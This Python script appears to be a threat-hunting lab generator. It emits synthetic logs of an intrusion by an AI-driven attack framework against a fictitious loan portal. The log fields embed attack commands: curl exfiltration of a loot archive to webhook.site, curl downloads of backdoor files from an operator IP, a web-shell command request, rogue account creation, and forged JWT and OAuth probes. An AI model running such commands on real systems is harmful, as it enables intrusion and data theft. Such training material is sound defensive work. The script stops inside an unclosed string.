#!/usr/bin/env python3
"""ARTEX (agentic AI attack framework) scenario for the BsidesLab index.

ARTEX is an LLM-driven penetration-testing harness (Go + Next.js console,
default port 8787) misused in real intrusions, Sep-Nov 2026. Its tell is
BEHAVIOUR and RHYTHM, not a binary: machine-paced request bursts, baseline
"not found" probing, forged login inputs, distributed password spray, a planted
web shell and WinRM/PsExec pivoting.

This pack replays that behaviour against a fictitious customer portal so
attendees can hunt it and write detections:
  SRV-WEB-01  IIS + PHP (FastCGI) + MySQL, portal.contoso-lab.example
  SRV-SQL-01  existing database server, reached later over WinRM, where the
              operator deploys BLOODALCHEMY (VAPOR PANDA's backdoor, real C2)

                      ---- WHAT THIS FILE IS ----
It is a SYNTHETIC LOG GENERATOR, exactly like generate_sidecopy.py. It emits
IIS access, Entra-style sign-in, MySQL audit, Sysmon and Security *log records*
describing each stage of the intrusion, and appends them to the lab index.

It contains NO attacker tooling: no web-shell code, no working injection
payload, no execution primitive. The web shell appears only as EVIDENCE in the
logs - a Sysmon FileCreate that records mysqld.exe writing a .php into the web
root, and w3wp.exe spawning shells. Nothing here runs, exploits or persists.

Attacker IPs, user agents and artefact names replay the published indicators
from MalwareMustDie (MMD-0072-2026) and ThreatDefence (Nov 2026). They are
written into log documents only and never contacted.
"""
import uuid
from datetime import datetime, timedelta, timezone

from lab_common import *  # noqa: F401,F403  (hosts, tokens, event builders)
from generate import http  # noqa: F401  (reuse lab machinery)
from generate_sidecopy import load_append, ensure_data_view

# ---------------------------------------------------------------------------
# Victim environment (fictitious)
# ---------------------------------------------------------------------------
PORTAL = "portal.contoso-lab.example"
WEB = {"name": "SRV-WEB-01", "ip": "172.16.10.25", "user": "svc-iis", "server": True,
       "sid": "S-1-5-21-3623811015-3361044348-30300820-2301", "browser": "chrome"}
SQL = BY_NAME["SRV-SQL-01"]
OFFICE_NAT = "192.0.2.254"            # staff egress (RFC 5737)
UPTIME_IP = "198.18.250.10"           # external uptime monitor
SCANNER_IP = "10.10.60.85"            # authorised internal vulnerability scanner

W3WP = r"C:\Windows\System32\inetsrv\w3wp.exe"
PHPCGI = r"C:\Program Files\PHP\v8.2\php-cgi.exe"
MYSQLD = r"C:\Program Files\MySQL\MySQL Server 8.0\bin\mysqld.exe"
MSDEPLOY = r"C:\Program Files\IIS\Microsoft Web Deploy V3\msdeploy.exe"
MAGICK = r"C:\Program Files\ImageMagick-7.1.1-Q16\magick.exe"
CURL = r"C:\Windows\System32\curl.exe"
WSMPROV = r"C:\Windows\System32\wsmprovhost.exe"
HOSTNAME_EXE = r"C:\Windows\System32\HOSTNAME.EXE"
WEBROOT = r"C:\inetpub\portal"
UPLOADS = WEBROOT + r"\uploads"

# ---------------------------------------------------------------------------
# Published ARTEX indicators (replayed as log/detection content only)
# ---------------------------------------------------------------------------
OPS_HOST = "38.244.50.120"            # operator host (open dir w/ CLAUDE.md)
SPRAY_IP = "144.172.64.99"            # password-spray source
KR_PROXIES = ["101.53.80.20", "205.214.59.31", "124.155.252.63",
              "154.201.79.246", "23.248.249.90"]       # shared proxies (no auto-block)
INTENT = "21861"                      # intent counter reused across artefacts
SHELL = "zzartx0000.php"              # published web-shell filename pattern
PROBE_ACCT = "ArtexProbe"             # published foothold account name
STAGE_DIR = r"C:\ProgramData\artx5v"  # published staging folder
PERSIST_OK = "ARTX_PERSIST_OK"        # published file marker
AGENT_MARK = "### ARTX-AGENT"         # published response marker
KEY_PARAM = "x9f3c2b7e"               # published ?k= shell key (may rotate)
HDR_KEY = "X-ARTX-KEY"                # published request header
CANARY = "/zzz-nonexistent-xyz123"    # published baseline-probe path
JWT_NONE = "eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9."   # published alg:none prefix
OAUTH_BAD = "code=AAAA&state=notvalidb64!!"              # published OAuth probe
WEBHOOK = "webhook.site"
WEBHOOK_IP = "192.0.2.77"             # lab address standing in for the service

# BLOODALCHEMY - VAPOR PANDA's follow-through after ARTEX access (CrowdStrike, 29 Oct 2026,
# "VAPOR PANDA Uses AI-Driven ARTEX to Scale a Global Espionage Campaign").
# PUBLISHED: the three C2 domains with their IPs, the three SHA-256s and the side-loading
# chain (GameHook binary renamed svchost.exe -> graphics-hook-filter64.dll -> decrypts
# graphics-hook_config.bin), and the sensor-coverage check (tasklist + folder listings).
# LAB ASSUMPTIONS (not in the report): download host/URLs, drop folder, file sizes,
# port 443 and the beacon rhythm.
BA_C2 = [("nginxmysql.com", "45.153.126.223"), ("sqlserver-sqlite.com", "89.46.234.50"),
         ("www.ddduuuppp.com", "192.121.47.20")]
BA_FILES = [("svchost.exe", "49fe70419fd19b81ca8d730a6ef7c1ec71b681d60b390761070d42686c7d2068", 187904),
            ("graphics-hook-filter64.dll", "3fb5a9fb3e2cb1d6208966bd4e55d10282d19c7250d827efa560463d60a12ee4", 146432),
            ("graphics-hook_config.bin", "364251838edfcf5ef1107fa692da3c5bd9a540482449f645992830134bf807ab", 391168)]
BA_DIR = r"C:\ProgramData\Microsoft\DeviceSync"       # lab assumption
BA_DL_HOST = OPS_HOST                                  # lab assumption: the operator's open directory

UA_NORMA = "norma/0.4"                                   # page-reading lib UA
UA_SPA = "Mozilla/5.0 (spa-api-recon)"
UA_SPIDER = "Mozilla/5.0 (spa-api-recon spider)"
UA_CANARY = f"artex-i{INTENT}-canary"
UA_WORKERS = ["artex-readonly/1.0", "artex-pentest/1.0", "artex-audit/1.0",
              "artex-verify/1.0", "ARTEX-worker/1.0", "scopeweaver"]
UA_SAFARI = ("Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 "
             "(KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1")
UA_APP = "ContosoLoans/4.2.1 (Android 14; SM-S918B)"
UA_UPTIME = "Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)"
UA_SCAN = "Mozilla/5.0 (compatible; ContosoVulnScan/3.1; +https://intranet.contoso-lab.example/scan)"

UPN = "@" + FQDN
SPRAY_USERS = sorted({h["user"] for h in HOSTS if not h["user"].startswith(("svc-", "it-", "ceo"))} |
                     {"agarg", "bkumar", "cmehta", "dsen", "eroy", "fkhan", "gbose", "hdas",
                      "irao", "jghosh", "kpal", "lnair", "mdutta", "nsaha", "oiyer", "pjain",
                      "rbasu", "sdey", "tsinha", "upaul", "vmitra", "wkapoor"})


# ---------------------------------------------------------------------------
# Log builders for the three new sources (pure ECS JSON documents)
# ---------------------------------------------------------------------------
def iis(t, src, method, path, query, status, ua, bytes_out=None, ms=None, truth="noise",
        user="-", hdr_key=False):
    bytes_out = bytes_out if bytes_out is not None else rnd.randint(300, 4000)
    ms = ms if ms is not None else rnd.randint(4, 180)
    bytes_in = rnd.randint(320, 900) if method == "GET" else rnd.randint(500, 2600)
    full = f"https://{PORTAL}{path}" + (f"?{query}" if query else "")
    e = {"event": {"kind": "event", "module": "iis", "dataset": "iis.access", "category": ["web"],
                   "type": ["access"], "action": "iis-access", "duration": ms * 1_000_000,
                   "outcome": "success" if status < 400 else "failure"},
         "host": {"name": WEB["name"], "hostname": WEB["name"].lower(), "ip": [WEB["ip"]],
                  "os": {"type": "windows", "family": "windows", "name": "Windows Server 2022"}},
         "agent": {"type": "filebeat", "name": WEB["name"], "version": "8.15.3"},
         "source": {"ip": src, "port": rnd.randint(1025, 65535)},
         "destination": {"ip": WEB["ip"], "port": 443, "domain": PORTAL},
         "url": {"full": full, "domain": PORTAL, "path": path, "scheme": "https",
                 **({"query": query} if query else {})},
         "http": {"version": "1.1", "request": {"method": method, "bytes": bytes_in},
                  "response": {"status_code": status, "bytes": bytes_out}},
         "user_agent": {"original": ua},
         "iis": {"access": {"site_name": "W3SVC2", "sub_status": 0, "win32_status": 0,
                            **({"request_headers": {HDR_KEY: KEY_PARAM}} if hdr_key else {})}},
         "message": (f'{t.strftime("%Y-%m-%d %H:%M:%S")} {WEB["ip"]} {method} {path} '
                     f'{query or "-"} 443 {user} {src} {ua.replace(" ", "+")} {status} {ms}')}
    if user != "-":
        e["user"] = {"name": user}
    emit(t, e, truth)


def signin(t, upn, ip, ua, code, app="Contoso Customer Portal", client="Browser",
           truth="noise", mfa=True):
    desc = {0: "Success",
            50126: "Error validating credentials due to invalid username or password.",
            50053: "Account is locked because the user tried to sign in too many times with an incorrect user ID or password.",
            50055: "The password is expired.",
            50034: "The user account does not exist in the directory."}[code]
    e = {"event": {"kind": "event", "module": "azure", "dataset": "azure.signinlogs",
                   "category": ["authentication"], "type": ["info"], "action": "Sign-in activity",
                   "outcome": "success" if code == 0 else "failure"},
         "cloud": {"provider": "azure"},
         "source": {"ip": ip},
         "user": {"name": upn.split("@")[0], "domain": FQDN, "email": upn},
         "user_agent": {"original": ua},
         "azure": {"signinlogs": {"category": "SignInLogs", "result_type": str(code),
                                  "result_description": desc,
                                  "properties": {"user_principal_name": upn, "app_display_name": app,
                                                 "client_app_used": client,
                                                 "is_interactive": client == "Browser",
                                                 "status": {"error_code": code},
                                                 "authentication_requirement":
                                                     "multiFactorAuthentication" if mfa else "singleFactorAuthentication",
                                                 "correlation_id": str(uuid.UUID(int=rnd.getrandbits(128), version=4))}}},
         "message": f"Sign-in {upn} from {ip}: {code} {desc[:60]}"}
    emit(t, e, truth)


def myq(t, query, status=0, cls="select", truth="noise", user="portal_app", wrote=None):
    e = {"event": {"kind": "event", "module": "mysql", "dataset": "mysql.audit",
                   "category": ["database"], "type": ["access"], "action": "query",
                   "outcome": "success" if status == 0 else "failure"},
         "host": {"name": WEB["name"], "hostname": WEB["name"].lower(), "ip": [WEB["ip"]]},
         "agent": {"type": "filebeat", "name": WEB["name"], "version": "8.15.3"},
         "user": {"name": user},
         "mysql": {"audit": {"query": query, "status": status, "command_class": cls,
                             "db": "portal", "connection_id": rnd.randint(1000, 9000),
                             "host": "localhost"}},
         "message": query[:300]}
    if wrote:
        e["mysql"]["audit"]["wrote_file"] = wrote
    emit(t, e, truth)


def ev_load(t, p, dll, sha256, signed, truth="noise"):
    """Sysmon event 7 (image loaded)."""
    name = dll.rsplit("\\", 1)[-1]
    e = win(p["h"], "sysmon", 7, ["library"], ["start"], "Image loaded", f"Image loaded: {dll}", p["user"])
    e["process"] = pf(p, full=False)
    e["dll"] = {"path": dll, "name": name, "hash": {"sha256": sha256},
                "code_signature": {"exists": signed, "trusted": signed}}
    e["winlog"]["event_data"] = {"Image": p["executable"], "ImageLoaded": dll, "ProcessGuid": p["entity_id"],
                                 "Hashes": "SHA256=" + sha256.upper(), "Signed": "true" if signed else "false"}
    emit(t, e, truth)


def sec(t, h, code, action, msg, ed, user=None, truth="noise"):
    cat = ["iam"] if code in (4720, 4732) else ["authentication"]
    etype = ["creation"] if code == 4720 else (["change"] if code == 4732 else ["start"])
    e = win(h, "security", code, cat, etype, action, msg, user)
    if code in (4624, 4625):
        e["event"]["outcome"] = "success" if code == 4624 else "failure"
    e["winlog"]["event_data"] = ed
    emit(t, e, truth)


# ---------------------------------------------------------------------------
# Background: customers, staff, monitoring, database and server noise
# ---------------------------------------------------------------------------
ASSETS = ["/assets/index-8f3c2a1d.js", "/assets/vendor-41be90c2.js",
          "/assets/index-77d0e1aa.css", "/assets/logo.svg", "/favicon.ico"]
CUST_UAS = [UA_CHROME, UA_EDGE, UA_SAFARI, UA_APP, UA_APP]


def cust_ip():
    return f"198.18.{rnd.randint(1, 254)}.{rnd.randint(1, 254)}"


def portal_noise(day, php):
    for _ in range(rnd.randint(50, 65)):                    # customer sessions
        t, ip, ua = rand_time(day, 3, 20), cust_ip(), rnd.choice(CUST_UAS)
        cid = rnd.randint(100001, 160000)
        reqs = []
        if ua != UA_APP:
            reqs = [("GET", "/", None, 200)] + [("GET", a, None, rnd.choice([200, 200, 304]))
                                                for a in rnd.sample(ASSETS, 3)]
        reqs += [("GET", "/api/v1/rates", None, 200), ("POST", "/api/v1/auth/login", None, 200),
                 ("GET", "/api/v1/account/profile", None, 200),
                 ("GET", "/api/v1/loans/inquiry", f"id={cid}", 200)]
        if rnd.random() < 0.08:
            reqs.append(("POST", "/api/v1/account/forgot_password", None, 200))
        for m, p, q, st in reqs:
            t += timedelta(milliseconds=rnd.randint(150, 9000))
            iis(t, ip, m, p, q, st, ua)
            if p == "/api/v1/loans/inquiry":
                myq(jit(t, 0.05), f"SELECT id,applicant_ref,amount,status FROM loan_inquiry WHERE id={cid}")
    for _ in range(rnd.randint(6, 10)):                     # staff admin console use
        t = rand_time(day, 4, 13)
        iis(t, OFFICE_NAT, "GET", "/admin/dashboard", None, 200, UA_EDGE, user="pmeyer")
        iis(jit(t + timedelta(seconds=20)), OFFICE_NAT, "GET", "/admin/reports/export", "region=APAC",
            200, UA_EDGE, rnd.randint(15000, 22000), user="pmeyer")
        myq(jit(t + timedelta(seconds=20)),
            "SELECT id,region,product,amount,status FROM loan_reports WHERE region='APAC'")
    for _ in range(rnd.randint(2, 4)):                      # KYC thumbnails: php-cgi -> cmd -> magick
        t = rand_time(day, 5, 15)
        img = f"{rnd.getrandbits(40):010x}"
        src_img, thumb = rf"{UPLOADS}\kyc\{img}.jpg", rf"{UPLOADS}\kyc\thumb_{img}.jpg"
        c = proc(WEB, EXE["cmd"], f'cmd.exe /c ""{MAGICK}" "{src_img}" -resize 320x320 "{thumb}""',
                 parent=php, user=None)
        ev_start(t, c, "false_positive")
        mg = proc(WEB, MAGICK, f'"{MAGICK}" "{src_img}" -resize 320x320 "{thumb}"', parent=c, user=None)
        ev_start(jit(t, 0.2), mg, "false_positive")
        ev_file(jit(t + timedelta(seconds=1)), mg, thumb, rnd.randint(9000, 40000), "false_positive")


def server_day(day):
    """IIS app-pool, PHP worker and routine OS chatter on SRV-WEB-01."""
    was = proc(WEB, "svchost", r"C:\Windows\system32\svchost.exe -k iissvcs", user=None)
    t = datetime(day.year, day.month, day.day, 2, tzinfo=timezone.utc) + timedelta(seconds=rnd.randint(0, 300))
    w3 = proc(WEB, W3WP, f'{W3WP} -ap "PortalAppPool" -v "v4.0" -a \\\\.\\pipe\\iisipm{guid()[1:9].lower()} -h "C:\\inetpub\\temp\\apppools\\PortalAppPool\\PortalAppPool.config"',
              parent=was, user=None)
    ev_start(t, w3)
    php = proc(WEB, PHPCGI, f'"{PHPCGI}"', parent=w3, user=None)
    ev_start(t + timedelta(seconds=3), php)
    svc = proc(WEB, "svchost", r"C:\Windows\system32\svchost.exe -k netsvcs -p", user=None)
    for _ in range(rnd.randint(10, 16)):
        tt = rand_time(day, 0, 24)
        dom = rnd.choice(["settings-win.data.microsoft.com", "ctldl.windowsupdate.com", "time.windows.com"])
        ev_dns(tt, svc, dom, ip_of(dom))
    return w3, php


def idp_noise(day):
    for u in SPRAY_USERS:
        for _ in range(rnd.randint(1, 3)):
            t = rand_time(day, 3, 13)
            ip = OFFICE_NAT if rnd.random() < 0.8 else cust_ip()
            if rnd.random() < 0.04:                          # honest typo, then success
                signin(t, u + UPN, ip, UA_EDGE, 50126)
                t += timedelta(seconds=rnd.randint(8, 40))
            signin(t, u + UPN, ip, rnd.choice([UA_EDGE, UA_CHROME]), 0,
                   rnd.choice(["Office 365 Exchange Online", "Microsoft Teams",
                               "Contoso Customer Portal", "OfficeHome"]))


def build_noise():
    days = [(T0 + timedelta(days=d)).date() for d in range(-2, 3)]
    php_of = {}
    for day in days:
        php_of[day] = server_day(day)
        portal_noise(day, php_of[day][1])
        idp_noise(day)
        for _ in range(rnd.randint(60, 90)):                # background DB work
            myq(rand_time(day, 0, 24), rnd.choice([
                "SELECT rate,product FROM rates WHERE active=1",
                "UPDATE sessions SET last_seen=NOW() WHERE sid=?",
                "SELECT id,email,role FROM portal_users WHERE email=?",
                "INSERT INTO audit_trail(actor,action,ts) VALUES(?,?,NOW())"]),
                cls=rnd.choice(["select", "update", "select", "insert"]))
    return days, php_of


def build_false_positives(days):
    FP = "false_positive"
    # 1. uptime monitor: perfectly regular single path (rhythm-hunt trap)
    t = (T0 - timedelta(days=1)).replace(hour=12, minute=0, second=7, microsecond=0)
    while t < T0 + timedelta(hours=8):
        iis(t, UPTIME_IP, "GET", "/api/internal/health", None, 200, UA_UPTIME, 61, 3, FP)
        t += timedelta(seconds=300)
    # 2. authorised vulnerability scan (recon-shaped; the clean twin of ARTEX recon)
    t = (T0 - timedelta(days=1)).replace(hour=1, minute=30, second=0, microsecond=0)
    paths = ["/.git/config", "/phpinfo.php", "/server-status", "/.env", "/web.config", "/backup.zip",
             "/swagger/", "/env.js", "/robots.txt", "/sitemap.xml", "/.DS_Store", "/console",
             "/actuator/env", "/wp-login.php", "/admin/", "/api/", "/trace.axd", "/elmah.axd"]
    for i in range(130):
        p = paths[i % len(paths)]
        st = 200 if p in ("/robots.txt", "/sitemap.xml", "/swagger/", "/env.js") else (
            302 if p.startswith("/admin") else 404)
        iis(t + timedelta(milliseconds=i * rnd.randint(500, 1400)), SCANNER_IP, "GET", p,
            "format=openapi" if p == "/swagger/" else None, st, UA_SCAN, truth=FP)
    # 3. developer reading source maps + API spec from the office (clean twin of app-reading)
    dev = BY_NAME["WS-DEV-10"]
    for day in days[1:3]:
        t = rand_time(day, 5, 11)
        for p, q in (("/assets/index-8f3c2a1d.js", None), ("/assets/index-8f3c2a1d.js.map", None),
                     ("/swagger/", "format=openapi"), ("/api/v1/rates", None)):
            t += timedelta(seconds=rnd.randint(2, 30))
            iis(t, OFFICE_NAT, "GET", p, q, 200, ua_for(dev), rnd.randint(2000, 900000), truth=FP)
    # 4. developer testing a webhook integration with curl (callback-hunt trap)
    t = rand_time(days[2], 6, 10)
    sh = proc(dev, "powershell", f'"{PS_PATH}" -NoLogo', parent=None)
    ev_start(t, sh, FP)
    hook = str(uuid.UUID(int=rnd.getrandbits(128), version=4))
    c = proc(dev, CURL, f'curl.exe -s -X POST https://{WEBHOOK}/{hook} -H "Content-Type: application/json" -d "{{\\"event\\":\\"loan.approved\\"}}"',
             parent=sh)
    ev_start(t + timedelta(seconds=40), c, FP)
    ev_dns(t + timedelta(seconds=41), c, WEBHOOK, WEBHOOK_IP, FP)
    ev_net(t + timedelta(seconds=41), c, WEBHOOK_IP, 443, WEBHOOK, FP)
    ev_proxy(t + timedelta(seconds=41), dev, "POST", f"https://{WEBHOOK}/{hook}", 200, 512, 160,
             "curl/8.9.1", WEBHOOK_IP, FP)
    # 5. Web Deploy publishing new PHP into the web root (clean twin of the shell write)
    t = rand_time(days[1], 4, 6)
    md = proc(WEB, MSDEPLOY, f'"{MSDEPLOY}" -verb:sync -source:package=D:\\deploy\\portal-2026.11.3.zip -dest:auto',
              user="svc-deploy")
    ev_start(t, md, FP)
    for i, f in enumerate(["index.php", r"api\v1\loans.php", r"api\v1\auth.php", r"admin\reports.php"]):
        ev_file(t + timedelta(seconds=5 + i), md, rf"{WEBROOT}\{f}", rnd.randint(2000, 60000), FP)
    # 6. service account with an expired password failing on a timer (spray-hunt trap)
    t = (T0 - timedelta(days=1)).replace(hour=14, minute=2, second=0, microsecond=0)
    for _ in range(36):
        signin(t, "svc-reporting" + UPN, OFFICE_NAT, "Microsoft.Identity.Client/4.61", 50055,
               "Contoso Reporting", "Mobile Apps and Desktop clients", FP, mfa=False)
        t += timedelta(seconds=300 + rnd.randint(-4, 4))


# ---------------------------------------------------------------------------
# The intrusion - every line below emits a LOG RECORD, nothing executable
# ---------------------------------------------------------------------------
def build_attack(php_of):
    A = "attack"
    B = (T0 - timedelta(days=1)).replace(hour=16, minute=40, second=0, microsecond=0)
    w3 = php_of[B.date()][0]

    def at(m, s=0):
        return B + timedelta(minutes=m, seconds=s, milliseconds=rnd.randint(0, 900))

    # --- Phase 1 (B+0): agent reads the application (norma/0.4 page-reader) -----------
    t = at(0)
    for p, q, st, size in (("/", None, 200, 3480), ("/assets/index-8f3c2a1d.js", None, 200, 612331),
                           ("/assets/index-8f3c2a1d.js.map", None, 200, 2214093),
                           ("/env.js", None, 200, 612), ("/assets/config.json", None, 200, 1404),
                           ("/swagger/", "format=openapi", 200, 48213),
                           ("/api/v1/mobile/config", None, 200, 2210)):
        t += timedelta(milliseconds=rnd.randint(300, 2200))
        iis(t, OPS_HOST, "GET", p, q, st, UA_NORMA, size, truth=A)

    # --- Phase 1b (B+6): route guessing, canary first, then a fast burst -------------
    routes = [("/api/v1/rates", None, 200), ("/api/v1/loans/inquiry", None, 400),
              ("/api/v1/account/profile", None, 401), ("/admin/reports/export", None, 302),
              ("/api/internal/debug/vars", None, 404), ("/api/v2/loans", None, 404),
              ("/api/v1/staff/directory", None, 403), ("/api/v1/auth/sso/login", None, 302),
              ("/api/v1/files/download", "name=..%2F..%2Fweb.config", 400),
              ("/backup/portal_2026.zip", None, 404), ("/api/v1/admin/users", None, 404),
              ("/api/v1/export/all", None, 404), ("/api/internal/config", None, 404),
              ("/api/v1/redirect", f"url=https%3A%2F%2Fartex-{INTENT}.oast.me%2F", 302)]
    t = at(6)
    for _ in range(7):
        t += timedelta(seconds=rnd.randint(40, 330))
        iis(t, OPS_HOST, "GET", CANARY, None, 404, rnd.choice([UA_CANARY, UA_SPA]), 1245, truth=A)
        for r in rnd.sample(routes, rnd.randint(6, 11)):
            t += timedelta(milliseconds=rnd.randint(250, 2600))
            iis(t, OPS_HOST, "GET", r[0], r[1], r[2], rnd.choice([UA_SPA, UA_SPIDER]), truth=A)

    # --- Phase 2 (B+50): login-flow abuse (forged tokens / OAuth state) --------------
    t = at(50)
    for i in range(6):
        t += timedelta(seconds=rnd.randint(3, 20))
        if i == 0:
            iis(t, OPS_HOST, "GET", "/api/v1/auth/sso/callback", OAUTH_BAD, 400,
                rnd.choice(UA_WORKERS), truth=A)
        else:
            # unsigned alg:none bearer token presented to a protected route (published IOC string)
            iis(t, OPS_HOST, "GET", "/api/v1/account/profile", f"access_token={JWT_NONE}", 401,
                rnd.choice(UA_WORKERS), truth=A)

    # --- Phase 3 (B+70): distributed password spray (~1 s cadence, UA per burst) ------
    t = at(70)
    spray_src = [SPRAY_IP] + KR_PROXIES
    targeted = rnd.sample(SPRAY_USERS, 22)
    for burst, src in enumerate(spray_src):
        ua = rnd.choice(UA_WORKERS)
        for u in targeted:
            t += timedelta(seconds=1, milliseconds=rnd.randint(-200, 200))
            signin(t, u + UPN, src, ua, 50126, "Contoso Customer Portal", "Browser", A, mfa=False)
        t += timedelta(seconds=rnd.randint(40, 120))
    # one credential works -> success from a proxy IP (spray-then-success)
    victim = targeted[7]
    t += timedelta(seconds=90)
    signin(t, victim + UPN, KR_PROXIES[1], rnd.choice(UA_WORKERS), 0,
           "Contoso Customer Portal", "Browser", A, mfa=False)

    # --- Phase 4 (B+120): SQLi aftermath -> web shell written by the DB engine --------
    # Logged as EVIDENCE only: a MySQL audit entry recording an OUTFILE write, and a
    # Sysmon FileCreate showing mysqld.exe produced a .php under the web root. No
    # payload body and no runnable injection string are generated.
    t = at(120)
    shell_path = rf"{UPLOADS}\{SHELL}"
    myq(t, f"[audit] portal_app issued OUTFILE write to {UPLOADS}\\{SHELL} "
           f"(abnormal: SELECT ... INTO OUTFILE from web user)", 0, "select", A,
        user="portal_app", wrote=shell_path)
    mysqld = proc(WEB, MYSQLD, f'"{MYSQLD}"', user=None, signed=True)
    ev_file(at(120, 2), mysqld, shell_path, 412, A)        # DB engine writes a .php == the tell
    # the file carries the published marker; recorded in the event, never as a live file
    EVENTS[-1]["file"]["marker"] = PERSIST_OK

    # --- Phase 5 (B+124): web-shell use -> service process spawns shells --------------
    t = at(124)
    iis(t, OPS_HOST, "GET", f"/uploads/{SHELL}", f"k={KEY_PARAM}&cmd=whoami", 200,
        rnd.choice(UA_WORKERS), truth=A, hdr_key=True)
    for i, (exe, cmd) in enumerate([("whoami", "whoami /all"),
                                    (HOSTNAME_EXE, "hostname"),
                                    ("tasklist", "tasklist /v"),
                                    ("nltest", "nltest /domain_trusts"),
                                    ("net", 'net group "Domain Admins" /domain'),
                                    ("systeminfo", "systeminfo")]):
        # the web shell runs each command through cmd.exe: w3wp -> cmd -> tool
        wrapper = proc(WEB, EXE["cmd"], r"cmd.exe /c " + cmd, parent=w3, user=None)
        ev_start(at(124, 5 + i * 4), wrapper, A)
        ev_start(at(124, 6 + i * 4), proc(WEB, exe, cmd, parent=wrapper, user=None), A)

    # --- Phase 6 (B+130): foothold - rogue local account + staging folder ------------
    t = at(130)
    cproc = proc(WEB, "net", f'net user {PROBE_ACCT} /add', parent=w3, user=None)
    ev_start(t, cproc, A)
    sec(at(130, 2), WEB, 4720, "added-user-account", "A user account was created.",
        {"TargetUserName": PROBE_ACCT, "TargetDomainName": WEB["name"],
         "SubjectUserName": "svc-iis", "SubjectDomainName": DOMAIN}, user="svc-iis", truth=A)
    for nm, purpose in ((f"i{INTENT}_recon.txt", 64), (f"i{INTENT}_loot.zip", 284113),
                        (f"i{INTENT}_creds.txt", 1820)):
        ev_file(at(130, 8), proc(WEB, EXE["cmd"], parent=w3, user=None), rf"{STAGE_DIR}\{nm}", purpose, A)

    # --- Phase 7 (B+140): exfil of collected output to webhook.site ------------------
    t = at(140)
    cl = proc(WEB, CURL, f'curl.exe -s -X POST https://{WEBHOOK}/i{INTENT} --data-binary @{STAGE_DIR}\\i{INTENT}_loot.zip',
              parent=w3, user=None)
    ev_start(t, cl, A)
    ev_dns(at(140, 1), cl, WEBHOOK, WEBHOOK_IP, A)
    ev_net(at(140, 1), cl, WEBHOOK_IP, 443, WEBHOOK, A)
    ev_proxy(at(140, 2), WEB, "POST", f"https://{WEBHOOK}/i{INTENT}", 200, 284113, 120,
             "curl/8.9.1", WEBHOOK_IP, A)

    # --- Phase 8 (B+150): pivot to the DB server over WinRM --------------------------
    t = at(150)
    for port in (5985, 5985, 5986):
        ev_net(jit(t), proc(WEB, EXE["cmd"], parent=w3, user=None), SQL["ip"], port, None, A)
        t += timedelta(seconds=rnd.randint(2, 8))
    sec(at(150, 20), SQL, 4624, "logged-in", "An account was successfully logged on.",
        {"TargetUserName": "svc-iis", "LogonType": "3", "IpAddress": WEB["ip"],
         "AuthenticationPackageName": "Negotiate", "WorkstationName": WEB["name"]},
        user="svc-iis", truth=A)
    wsm = proc(SQL, WSMPROV, f'"{WSMPROV}" -Embedding', user="svc-iis")
    ev_start(at(150, 22), wsm, A)
    ev_start(at(150, 26), proc(SQL, "whoami", "whoami /all", parent=wsm, user="svc-iis"), A)

    # --- Phase 8b (B+156): VAPOR PANDA follow-through - BLOODALCHEMY on SRV-SQL-01 -------
    # 1. sensor-coverage check: which EDR/telemetry agents are installed here?
    t = at(156)
    for cmd in ("tasklist /v", 'cmd.exe /c dir "C:\\Program Files\\CrowdStrike"',
                'cmd.exe /c dir "C:\\Program Files\\Elastic\\Agent"', 'cmd.exe /c dir "C:\\Windows\\Sysmon64.exe"'):
        exe = "tasklist" if cmd.startswith("tasklist") else EXE["cmd"]
        ev_start(t, proc(SQL, exe, cmd, parent=wsm, user="svc-iis"), A)
        t += timedelta(seconds=rnd.randint(3, 14))
    # 2. fetch the three BLOODALCHEMY files from the operator's open directory
    t = at(158)
    ev_start(t, proc(SQL, EXE["cmd"], f'cmd.exe /c mkdir "{BA_DIR}"', parent=wsm, user="svc-iis"), A)
    for name, digest, size in BA_FILES:
        t += timedelta(seconds=rnd.randint(4, 12))
        url = f"http://{BA_DL_HOST}/{name}"
        cu = proc(SQL, CURL, f'curl.exe -s -o "{BA_DIR}\\{name}" {url}', parent=wsm, user="svc-iis")
        ev_start(t, cu, A)
        ev_net(jit(t, 0.3), cu, BA_DL_HOST, 80, None, A)
        ev_proxy(jit(t, 0.6), SQL, "GET", url, 200, 190, size, "curl/8.9.1", BA_DL_HOST, A)
        ev_file(jit(t + timedelta(seconds=1)), cu, rf"{BA_DIR}\{name}", size, A)
        EVENTS[-1]["file"]["hash"] = {"sha256": digest}
    # 3. run the renamed GameHook binary; it side-loads the malicious DLL
    masq_path = rf"{BA_DIR}\svchost.exe"
    masq = proc(SQL, masq_path, f'"{masq_path}"', parent=wsm, user="svc-iis", sha256=BA_FILES[0][1])
    ev_start(at(160), masq, A)
    ev_load(at(160, 1), masq, rf"{BA_DIR}\graphics-hook-filter64.dll", BA_FILES[1][1], False, A)
    # 4. HTTPS C2 to the published BLOODALCHEMY infrastructure, until containment
    t, n = at(161), 0
    while t < T0 + timedelta(hours=5):
        dom, ip = BA_C2[n % 3]
        if n % 4 == 0:
            ev_dns(t, masq, dom, ip, A)
        ev_net(jit(t, 0.2), masq, ip, 443, dom, A)
        ev_proxy(jit(t, 0.5), SQL, "CONNECT", f"https://{dom}/", 200, rnd.randint(900, 1700),
                 rnd.randint(400, 4200), "-", ip, A)
        t += timedelta(seconds=rnd.randint(240, 420))
        n += 1

    # --- Phase 9 (B+160..): low-and-slow record harvesting through the API -----------
    t = at(160)
    end = B + timedelta(hours=18)
    while t < end:
        cid = rnd.randint(100001, 160000)
        iis(t, KR_PROXIES[1], "GET", "/api/v1/loans/inquiry", f"id={cid}", 200,
            rnd.choice(UA_WORKERS), 1860, truth=A)
        myq(jit(t, 0.05),
            f"SELECT id,applicant_ref,pan,amount,status,phone FROM loan_inquiry WHERE id={cid}",
            truth=A)
        t += timedelta(seconds=rnd.randint(18, 70))


# ---------------------------------------------------------------------------
# Entrypoint
# ---------------------------------------------------------------------------
HUNTS = """
Suggested hunts (Kibana > Discover, last 7 days):

  KQL  url.path : "/zzz-nonexistent-xyz123"
  KQL  http.response.status_code >= 400 and user_agent.original : (*artex* or "norma/0.4" or *spa-api-recon*)
  EQL  sequence by host.name
         [network where destination.port in (5985, 5986)]
         [process where process.name == "wsmprovhost.exe"]
  EQL  file where process.name == "mysqld.exe" and file.extension == "php"
  ES|QL  spray rhythm: bucket azure.signinlogs failures by source.ip, require
         >=20 distinct users and a small median inter-attempt gap.
